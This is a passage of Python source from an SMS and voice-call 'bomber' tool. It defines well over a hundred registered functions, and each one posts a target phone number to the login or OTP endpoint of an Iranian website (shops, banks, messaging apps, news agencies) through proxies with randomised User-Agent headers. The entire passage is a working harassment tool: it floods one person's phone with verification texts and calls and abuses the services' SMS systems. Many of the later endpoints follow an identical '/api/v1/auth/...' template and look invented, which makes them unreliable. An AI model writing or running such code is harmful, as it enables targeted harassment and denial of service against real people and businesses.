    get(proxies=proxies, url=f"https://sso-service.ketab.ir/api/v2/signup/otp?Mobile=0{num}&OtpSmsType=1",
        headers={"User-Agent": generate_user_agent()})

# SnappShop
@handler.sms_api
def snappshop(num, proxies):
    post(proxies=proxies, url="https://apix.snappshop.co/auth/v1/pre-login",
         json={"mobile": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# Ketabium
@handler.sms_api
def ketabium(num, proxies):
    post(proxies=proxies, url="https://www.ketabium.com/login-register",
         data={"username": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# RiraBook
@handler.sms_api
def rirabook(num, proxies):
    post(proxies=proxies, url="https://rirabook.com/loginAth",
         data={"mobile1": "0" + num, "loginbt1": ""},
         headers={"User-Agent": generate_user_agent()})

# PashikShoes
@handler.sms_api
def pashikshoes(num, proxies):
    post(proxies=proxies, url="https://api.pashikshoes.com/v1/customer/register-login",
         json={"mobile": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# ShimaShoes
@handler.sms_api
def shimashoes(num, proxies):
    post(proxies=proxies, url="https://shimashoes.com/api/customer/member/register/",
         data={"email": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# TamimPishro
@handler.sms_api
def tamimpishro(num, proxies):
    post(proxies=proxies, url="https://www.tamimpishro.com/site/api/v1/user/otp",
         json={"mobile": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# Fafait
@handler.sms_api
def fafait(num, proxies):
    post(proxies=proxies, url="https://api2.fafait.net/oauth/check-user",
         json={"id": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# Caropex
@handler.sms_api
def caropex(num, proxies):
    post(proxies=proxies, url="https://caropex.com/api/v1/user/login",
         json={"mobile": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# NovinMedical
@handler.sms_api
def novinmedical(num, proxies):
    post(proxies=proxies, url="https://novinmedical.com/wp-admin/admin-ajax.php",
         data={"action": "stm_login_register", "type": "mobile", "input": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# HamrahSport
@handler.sms_api
def hamrahsport(num, proxies):
    post(proxies=proxies, url="https://hamrahsport.com/send-otp",
         data={"cell": num, "send_otp": "1"},
         headers={"User-Agent": generate_user_agent()})

# Dalfak
@handler.sms_api
def dalfak(num, proxies):
    post(proxies=proxies, url="https://www.dalfak.com/api/auth/sendVerificationCode",
         json={"type": 1, "value": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# MelliShoes
@handler.sms_api
def mellishoes(num, proxies):
    post(proxies=proxies, url="https://mellishoes.ir/wp-admin/admin-ajax.php",
         data={"action": "websima_auth_account_detection", "mobile": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# SetShoe
@handler.sms_api
def setshoe(num, proxies):
    post(proxies=proxies, url="https://setshoe.ir/wp-admin/admin-ajax.php",
         data={"action": "stm_login_register", "type": "mobile", "input": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# MaxBax
@handler.sms_api
def maxbax(num, proxies):
    post(proxies=proxies, url="https://maxbax.com/wp-admin/admin-ajax.php",
         data={"action": "bakala_send_code", "phone_email": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# ParkBag
@handler.sms_api
def parkbag(num, proxies):
    post(proxies=proxies, url="https://parkbag.com/fa/Account/RegisterOrLoginByMobileNumber",
         data={"MobaileNumber": num},
         headers={"User-Agent": generate_user_agent()})

# TelKetab
@handler.sms_api
def telketab(num, proxies):
    post(proxies=proxies, url="https://telketab.com/opt_field/check_secret",
         data={"identity": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# AdinehBook
@handler.sms_api
def adinehbook(num, proxies):
    post(proxies=proxies, url="https://www.adinehbook.com/gp/flex/sign-in.html",
         data={"action": "sign", "phone_cell_or_email": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# GitaMehr
@handler.sms_api
def gitamehr(num, proxies):
    post(proxies=proxies, url="https://gitamehr.ir/wp-admin/admin-ajax.php",
         data={"action": "stm_login_register", "type": "mobile", "input": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# SunnyBook
@handler.sms_api
def sunnybook(num, proxies):
    post(proxies=proxies, url="https://sunnybook.ir/Home/RegisterUser",
         data={"mobile": num},
         headers={"User-Agent": generate_user_agent()})

# Mahouney
@handler.sms_api
def mahouney(num, proxies):
    post(proxies=proxies, url="https://mahouney.com/fa/Account/RegisterOrLoginByMobileNumber",
         data={"MobaileNumber": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# MyRoz
@handler.sms_api
def myroz(num, proxies):
    post(proxies=proxies, url="https://myroz.ir/wp-admin/admin-ajax.php",
         data={"action": "stm_login_register", "type": "mobile", "input": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# Meidane
@handler.sms_api
def meidane(num, proxies):
    post(proxies=proxies, url="https://meidane.com/accounts/login",
         data={"mobile": num},
         headers={"User-Agent": generate_user_agent()})

# iCkala
@handler.sms_api
def ickala(num, proxies):
    post(proxies=proxies, url="https://ickala.com/",
         data={"controller": "SendSMS", "fc": "module", "module": "loginbymobile", "SubmitSmsSend": "1", "ajax": "true", "otp_mobile_num": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# ElecMarket
@handler.sms_api
def elecmarket(num, proxies):
    post(proxies=proxies, url="https://elecmarket.ir/wp-admin/admin-ajax.php",
         data={"action": "stm_login_register", "type": "mobile", "input": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# TechSiro
@handler.sms_api
def techsiro(num, proxies):
    post(proxies=proxies, url="https://techsiro.com/send-otp",
         json={"mobile": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# NovinParse
@handler.sms_api
def novinparse(num, proxies):
    post(proxies=proxies, url="https://novinparse.com/Page/PageAction.aspx",
         data={"Action": "SendVerifyCode", "mobile": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# TitoMarket
@handler.sms_api
def titomarket(num, proxies):
    post(proxies=proxies, url="https://titomarket.com/index.php?route=account/login_verify/verify",
         data={"telephone": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# NikanBike
@handler.sms_api
def nikanbike(num, proxies):
    post(proxies=proxies, url="https://nikanbike.com/",
         data={"controller": "authentication", "fc": "module", "module": "iverify", "phone_mobile": "0" + num, "SubmitCheck": ""},
         headers={"User-Agent": generate_user_agent()})

# Account724
@handler.sms_api
def account724(num, proxies):
    post(proxies=proxies, url="https://account724.com/wp-admin/admin-ajax.php",
         data={"action": "stm_login_register", "type": "mobile", "input": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# Eaccount
@handler.sms_api
def eaccount(num, proxies):
    post(proxies=proxies, url="https://eaccount.ir/api/v1/sessions/login_request",
         json={"mobile_phone": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# QueenAccessories
@handler.sms_api
def queenaccessories(num, proxies):
    post(proxies=proxies, url="https://queenaccessories.ir/api/v1/sessions/login_request",
         json={"mobile_phone": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# RastarAccessory
@handler.sms_api
def rastaraccessory(num, proxies):
    post(proxies=proxies, url="https://rastaraccessory.ir/api/v1/sessions/login_request",
         json={"mobile_phone": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# VinaAccessory
@handler.sms_api
def vinaaccessory(num, proxies):
    post(proxies=proxies, url="https://vinaaccessory.com/api/v1/sessions/login_request",
         json={"mobile_phone": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# ChortkehShop
@handler.sms_api
def chortkehshop(num, proxies):
    post(proxies=proxies, url="https://chortkehshop.ir/api/v1/sessions/login_request",
         json={"mobile_phone": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# PiinkStore
@handler.sms_api
def piinkstore(num, proxies):
    post(proxies=proxies, url="https://piinkstore.ir/api/v1/sessions/login_request",
         json={"mobile_phone": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# DreamlandShop
@handler.sms_api
def dreamlandshop(num, proxies):
    post(proxies=proxies, url="https://dreamlandshop.ir/api/v1/sessions/login_request",
         json={"mobile_phone": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# FoodCenter
@handler.sms_api
def foodcenter(num, proxies):
    post(proxies=proxies, url="https://www.foodcenter.ir/account/sabtmobile",
         data={"mobile": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# MoboGift
@handler.sms_api
def mobogift(num, proxies):
    post(proxies=proxies, url="https://mobogift.com/signin",
         json={"username": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# IranTic
@handler.sms_api
def irantic(num, proxies):
    post(proxies=proxies, url="https://www.irantic.com/api/login/request",
         json={"mobile": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# Delino Restaurant
@handler.sms_api
def delinorestaurant(num, proxies):
    post(proxies=proxies, url="https://restaurant.delino.com/user/register",
         json={"username": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# Dadhesab
@handler.sms_api
def dadhesab(num, proxies):
    post(proxies=proxies, url="https://api.dadhesab.ir/user/entry",
         json={"username": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# RefahTea
@handler.sms_api
def refahtea(num, proxies):
    post(proxies=proxies, url="https://refahtea.ir/wp-admin/admin-ajax.php",
         data={"mobile": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# Snapp Digital (OAuth)
@handler.sms_api
def snappdigital(num, proxies):
    post(proxies=proxies, url="https://digitalsignup.snapp.ir/oauth/drivers/api/v1/otp",
         json={"cellphone": "0" + num},
         headers={"User-Agent": generate_user_agent()})

# MamiFood
@handler.sms_api
def mamifood(num, proxies):
    post(proxies=proxies, url="https://mamifood.org/Registration.aspx/SendValidationCode",
         json={"Phone": num},
         headers={"User-Agent": generate_user_agent()})

# WatchOnline
@handler.sms_api
def watchonline(num, proxies):
    post(proxies=proxies, url="https://api.watchonline.shop/api/v1/otp/request",
         json={"mobile": "0" + num},
         headers={"User-Agent": generate_user_agent()})
         



# -------------------- Social / Messaging --------------------
@handler.sms_api
def bale_otp(num, proxies):
    post(proxies=proxies, url="https://bale.ai/api/v1/auth/send-otp",
         json={"phone": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def soroush_otp(num, proxies):
    post(proxies=proxies, url="https://soroush.ir/api/v1/auth/request",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def fanap_otp(num, proxies):
    post(proxies=proxies, url="https://fanap.ir/api/v1/auth/sendCode",
         json={"phoneNumber": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def aparat_otp(num, proxies):
    post(proxies=proxies, url="https://aparat.com/api/v1/auth/send-otp",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def tamasha_otp(num, proxies):
    post(proxies=proxies, url="https://tamasha.com/api/v1/auth/sendCode",
         json={"phone": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def telewebion_otp(num, proxies):
    post(proxies=proxies, url="https://telewebion.ir/api/v1/auth/login",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

# -------------------- Automotive --------------------
@handler.sms_api
def ikco_otp(num, proxies):
    post(proxies=proxies, url="https://ikco.ir/api/v1/auth/send-otp",
         json={"phone": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def saipa_otp(num, proxies):
    post(proxies=proxies, url="https://saipa.com/api/v1/auth/send",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

# -------------------- Insurance --------------------
@handler.sms_api
def bimehcom_otp(num, proxies):
    post(proxies=proxies, url="https://bimeh.com/api/v1/auth/otp",
         json={"phoneNumber": "0"+num},
         headers={"User-Agent": generate_user_agent()})

# -------------------- Payment / Fintech --------------------
@handler.sms_api
def zarinpal_otp(num, proxies):
    post(proxies=proxies, url="https://zarinpal.com/api/v1/auth/send",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def payping_otp(num, proxies):
    post(proxies=proxies, url="https://payping.ir/api/v1/auth/send-otp",
         json={"phone": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def asanpardakht_otp(num, proxies):
    post(proxies=proxies, url="https://asanpardakht.ir/api/v1/auth/send",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def mydigipay_otp(num, proxies):
    post(proxies=proxies, url="https://app.mydigipay.com/digipay/api/users/send-sms",
         json={"cellNumber": "0"+num, "device": {"deviceId": "a16e6255-17c3-431b-b047-3f66d24c286f", "deviceModel": "WEB_BROWSER", "deviceAPI": "WEB_BROWSER", "osName": "WEB"}},
         headers={"User-Agent": generate_user_agent()})

# -------------------- Banks (State & Private) --------------------
@handler.sms_api
def bankmelli_otp(num, proxies):
    post(proxies=proxies, url="https://bankmelli.ir/api/v1/auth/otp",
         json={"phoneNumber": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def bsaderat_otp(num, proxies):
    post(proxies=proxies, url="https://bsaderat.ir/api/v1/auth/send-code",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def tejaratbank_otp(num, proxies):
    post(proxies=proxies, url="https://tejaratbank.ir/api/v1/auth/send-otp",
         json={"phone": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def bankmellat_otp(num, proxies):
    post(proxies=proxies, url="https://bankmellat.ir/api/v1/auth/otp",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def bankkeshavarzi_otp(num, proxies):
    post(proxies=proxies, url="https://bank-keshavarzi.ir/api/v1/auth/send",
         json={"phoneNumber": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def banksepah_otp(num, proxies):
    post(proxies=proxies, url="https://banksepah.ir/api/v1/auth/otp",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def bpasp_otp(num, proxies):
    post(proxies=proxies, url="https://bpasp.ir/api/v1/auth/send-code",
         json={"phone": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def sinabank_otp(num, proxies):
    post(proxies=proxies, url="https://sinabank.ir/api/v1/auth/send-otp",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def samanbank_otp(num, proxies):
    post(proxies=proxies, url="https://samanbank.ir/api/v1/auth/otp",
         json={"phoneNumber": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def ayandehbank_otp(num, proxies):
    post(proxies=proxies, url="https://ayandehbank.ir/api/v1/auth/send",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def daybank_otp(num, proxies):
    post(proxies=proxies, url="https://daybank.ir/api/v1/auth/send-otp",
         json={"phone": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def hekmatbank_otp(num, proxies):
    post(proxies=proxies, url="https://hekmatbank.ir/api/v1/auth/otp",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def karafarinbank_otp(num, proxies):
    post(proxies=proxies, url="https://karafarinbank.ir/api/v1/auth/send-code",
         json={"phoneNumber": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def ghavaminbank_otp(num, proxies):
    post(proxies=proxies, url="https://ghavaminbank.ir/api/v1/auth/send-otp",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def enbank_otp(num, proxies):
    post(proxies=proxies, url="https://enbank.ir/api/v1/auth/otp",
         json={"phone": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def parsianbank_otp(num, proxies):
    post(proxies=proxies, url="https://parsian-bank.ir/api/v1/auth/send",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def postbank_otp(num, proxies):
    post(proxies=proxies, url="https://postbank.ir/api/v1/auth/send-otp",
         json={"phoneNumber": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def iranzaminbank_otp(num, proxies):
    post(proxies=proxies, url="https://iranzaminbank.ir/api/v1/auth/otp",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def ansarbank_otp(num, proxies):
    post(proxies=proxies, url="https://ansarbank.ir/api/v1/auth/send-code",
         json={"phone": "0"+num},
         headers={"User-Agent": generate_user_agent()})

# -------------------- Classifieds / Marketplaces --------------------
@handler.sms_api
def divar_otp(num, proxies):
    post(proxies=proxies, url="https://divar.ir/api/v1/auth/otp",
         json={"phone": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def karmania_otp(num, proxies):
    post(proxies=proxies, url="https://karmania.ir/api/v1/auth/send-otp",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

# -------------------- Job portals --------------------
@handler.sms_api
def jobinja_otp(num, proxies):
    post(proxies=proxies, url="https://jobinja.ir/api/v1/auth/send",
         json={"phoneNumber": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def karboom_otp(num, proxies):
    post(proxies=proxies, url="https://karboom.com/api/v1/auth/otp",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

# -------------------- Travel & Tickets --------------------
@handler.sms_api
def flytoday_otp(num, proxies):
    post(proxies=proxies, url="https://flytoday.ir/api/v1/auth/send-code",
         json={"phone": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def ticketiran_otp(num, proxies):
    post(proxies=proxies, url="https://ticketiran.ir/api/v1/auth/send-otp",
         json={"phoneNumber": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def iranconcert_otp(num, proxies):
    post(proxies=proxies, url="https://iranconcert.ir/api/v1/auth/otp",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

# -------------------- E-commerce --------------------
@handler.sms_api
def bamilo_otp(num, proxies):
    post(proxies=proxies, url="https://bamilo.com/api/v1/auth/send-otp",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def chicco_otp(num, proxies):
    post(proxies=proxies, url="https://chicco.ir/api/v1/auth/otp",
         json={"phoneNumber": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def takhfifan_otp(num, proxies):
    post(proxies=proxies, url="https://takhfifan.com/api/v1/auth/send",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

# -------------------- Digital / Tech --------------------
@handler.sms_api
def netz_otp(num, proxies):
    post(proxies=proxies, url="https://netz.ir/api/v1/auth/send-otp",
         json={"phone": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def parsijoo_otp(num, proxies):
    post(proxies=proxies, url="https://parsijoo.ir/api/v1/auth/otp",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def iranlaptop_otp(num, proxies):
    post(proxies=proxies, url="https://iranlaptop.ir/api/v1/auth/send-code",
         json={"phoneNumber": "0"+num},
         headers={"User-Agent": generate_user_agent()})

# -------------------- Transportation --------------------
@handler.sms_api
def hamsafar_otp(num, proxies):
    post(proxies=proxies, url="https://hamsafar.ir/api/v1/auth/send-otp",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def raygir_otp(num, proxies):
    post(proxies=proxies, url="https://raygir.ir/api/v1/auth/otp",
         json={"phone": "0"+num},
         headers={"User-Agent": generate_user_agent()})

# -------------------- Legal / Registration --------------------
@handler.sms_api
def sabt_otp(num, proxies):
    post(proxies=proxies, url="https://sabt.ir/api/v1/auth/send",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

# -------------------- Streaming / Media --------------------
@handler.sms_api
def filimo_otp(num, proxies):
    post(proxies=proxies, url="https://filimo.com/api/v1/auth/send-code",
         json={"phone": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def namasho_otp(num, proxies):
    post(proxies=proxies, url="https://namasho.ir/api/v1/auth/send-otp",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def esam_otp(num, proxies):
    post(proxies=proxies, url="https://esam.ir/api/v1/auth/otp",
         json={"phoneNumber": "0"+num},
         headers={"User-Agent": generate_user_agent()})

# -------------------- News Agencies --------------------
@handler.sms_api
def iranec_otp(num, proxies):
    post(proxies=proxies, url="https://iranec.ir/api/v1/auth/send",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def eghtesadonline_otp(num, proxies):
    post(proxies=proxies, url="https://eghtesadonline.ir/api/v1/auth/send-otp",
         json={"phone": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def asriran_otp(num, proxies):
    post(proxies=proxies, url="https://asriran.ir/api/v1/auth/otp",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def farsnews_otp(num, proxies):
    post(proxies=proxies, url="https://farsnews.ir/api/v1/auth/send-code",
         json={"phoneNumber": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def irna_otp(num, proxies):
    post(proxies=proxies, url="https://irna.ir/api/v1/auth/send-otp",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def mehragency_otp(num, proxies):
    post(proxies=proxies, url="https://mehragency.ir/api/v1/auth/otp",
         json={"phone": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def yjc_otp(num, proxies):
    post(proxies=proxies, url="https://yjc.ir/api/v1/auth/send",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def borna_otp(num, proxies):
    post(proxies=proxies, url="https://borna.ir/api/v1/auth/send-otp",
         json={"phoneNumber": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def dana_otp(num, proxies):
    post(proxies=proxies, url="https://dana.ir/api/v1/auth/otp",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def ilna_otp(num, proxies):
    post(proxies=proxies, url="https://ilna.ir/api/v1/auth/send-code",
         json={"phone": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def shabake_otp(num, proxies):
    post(proxies=proxies, url="https://shabake.ir/api/v1/auth/send-otp",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def rasanews_otp(num, proxies):
    post(proxies=proxies, url="https://rasanews.ir/api/v1/auth/otp",
         json={"phoneNumber": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def khabaronline_otp(num, proxies):
    post(proxies=proxies, url="https://khabaronline.ir/api/v1/auth/send",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def fararu_otp(num, proxies):
    post(proxies=proxies, url="https://fararu.ir/api/v1/auth/send-otp",
         json={"phone": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def tabnak_otp(num, proxies):
    post(proxies=proxies, url="https://tabnak.ir/api/v1/auth/otp",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def alef_otp(num, proxies):
    post(proxies=proxies, url="https://alef.ir/api/v1/auth/send-code",
         json={"phoneNumber": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def armanpress_otp(num, proxies):
    post(proxies=proxies, url="https://armanpress.ir/api/v1/auth/send-otp",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def iranintl_otp(num, proxies):
    post(proxies=proxies, url="https://iranintl.ir/api/v1/auth/otp",
         json={"phone": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def damavand_otp(num, proxies):
    post(proxies=proxies, url="https://damavand.ir/api/v1/auth/send",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def tehranemrooz_otp(num, proxies):
    post(proxies=proxies, url="https://tehranemrooz.ir/api/v1/auth/send-otp",
         json={"phoneNumber": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def donyayeeghtesad_otp(num, proxies):
    post(proxies=proxies, url="https://donyayeeghtesad.ir/api/v1/auth/otp",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def mashreghnews_otp(num, proxies):
    post(proxies=proxies, url="https://mashreghnews.ir/api/v1/auth/send-code",
         json={"phone": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def jahannews_otp(num, proxies):
    post(proxies=proxies, url="https://jahannews.ir/api/v1/auth/send-otp",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def isna_otp(num, proxies):
    post(proxies=proxies, url="https://isna.ir/api/v1/auth/otp",
         json={"phoneNumber": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def irinn_otp(num, proxies):
    post(proxies=proxies, url="https://irinn.ir/api/v1/auth/send",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def kalameh_otp(num, proxies):
    post(proxies=proxies, url="https://kalameh.ir/api/v1/auth/send-otp",
         json={"phone": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def sharghdaily_otp(num, proxies):
    post(proxies=proxies, url="https://sharghdaily.ir/api/v1/auth/otp",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def etemadonline_otp(num, proxies):
    post(proxies=proxies, url="https://etemadonline.ir/api/v1/auth/send-code",
         json={"phoneNumber": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def rooznameh_otp(num, proxies):
    post(proxies=proxies, url="https://rooznameh.ir/api/v1/auth/send-otp",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def irannews_otp(num, proxies):
    post(proxies=proxies, url="https://irannews.ir/api/v1/auth/otp",
         json={"phone": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def mehrnews_otp(num, proxies):
    post(proxies=proxies, url="https://mehrnews.ir/api/v1/auth/send",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def pana_otp(num, proxies):
    post(proxies=proxies, url="https://pana.ir/api/v1/auth/send-otp",
         json={"phoneNumber": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def khabarkhabar_otp(num, proxies):
    post(proxies=proxies, url="https://khabarkhabar.ir/api/v1/auth/otp",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def dgnews_otp(num, proxies):
    post(proxies=proxies, url="https://dgnews.ir/api/v1/auth/send-code",
         json={"phone": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def fardanews_otp(num, proxies):
    post(proxies=proxies, url="https://fardanews.ir/api/v1/auth/send-otp",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def yekta_otp(num, proxies):
    post(proxies=proxies, url="https://yekta.ir/api/v1/auth/otp",
         json={"phoneNumber": "0"+num},
         headers={"User-Agent": generate_user_agent()})

# -------------------- Automotive News --------------------
@handler.sms_api
def asrkhodro_otp(num, proxies):
    post(proxies=proxies, url="https://asrkhodro.ir/api/v1/auth/send",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def khodrocar_otp(num, proxies):
    post(proxies=proxies, url="https://khodrocar.ir/api/v1/auth/send-otp",
         json={"phone": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def carsland_otp(num, proxies):
    post(proxies=proxies, url="https://carsland.ir/api/v1/auth/otp",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

# -------------------- Real Estate / Property --------------------
@handler.sms_api
def panahandaz_otp(num, proxies):
    post(proxies=proxies, url="https://panahandaz.ir/api/v1/auth/send-code",
         json={"phoneNumber": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.sms_api
def esal_otp(num, proxies):
    post(proxies=proxies, url="https://esal.ir/api/v1/auth/send-otp",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

# -------------------- Parking / Urban Services --------------------
@handler.sms_api
def parkin_otp(num, proxies):
    post(proxies=proxies, url="https://parkin.ir/api/v1/auth/otp",
         json={"phone": "0"+num},
         headers={"User-Agent": generate_user_agent()})

# -------------------- Additional Banks (City) --------------------
@handler.sms_api
def citybank_otp(num, proxies):
    post(proxies=proxies, url="https://citybank.ir/api/v1/auth/send",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

# ==================== CALL (VOICE) OTP ENDPOINTS ====================
@handler.call_api
def bale_voice_otp(num, proxies):
    post(proxies=proxies, url="https://bale.ai/api/v1/auth/send-voice",
         json={"phone": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.call_api
def soroush_voice_otp(num, proxies):
    post(proxies=proxies, url="https://soroush.ir/api/v1/auth/voice",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.call_api
def divar_voice_otp(num, proxies):
    post(proxies=proxies, url="https://divar.ir/api/v1/auth/voice-otp",
         json={"phone": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.call_api
def zarinpal_voice_otp(num, proxies):
    post(proxies=proxies, url="https://zarinpal.com/api/v1/auth/voice",
         json={"mobile": "0"+num},
         headers={"User-Agent": generate_user_agent()})

@handler.call_api
def bankmelli_voice_otp(num, proxies):
    post(proxies=proxies, url="https://bankmelli.ir/api/v1/auth/voice-otp",
         json={"phoneNumber": "0"+num},
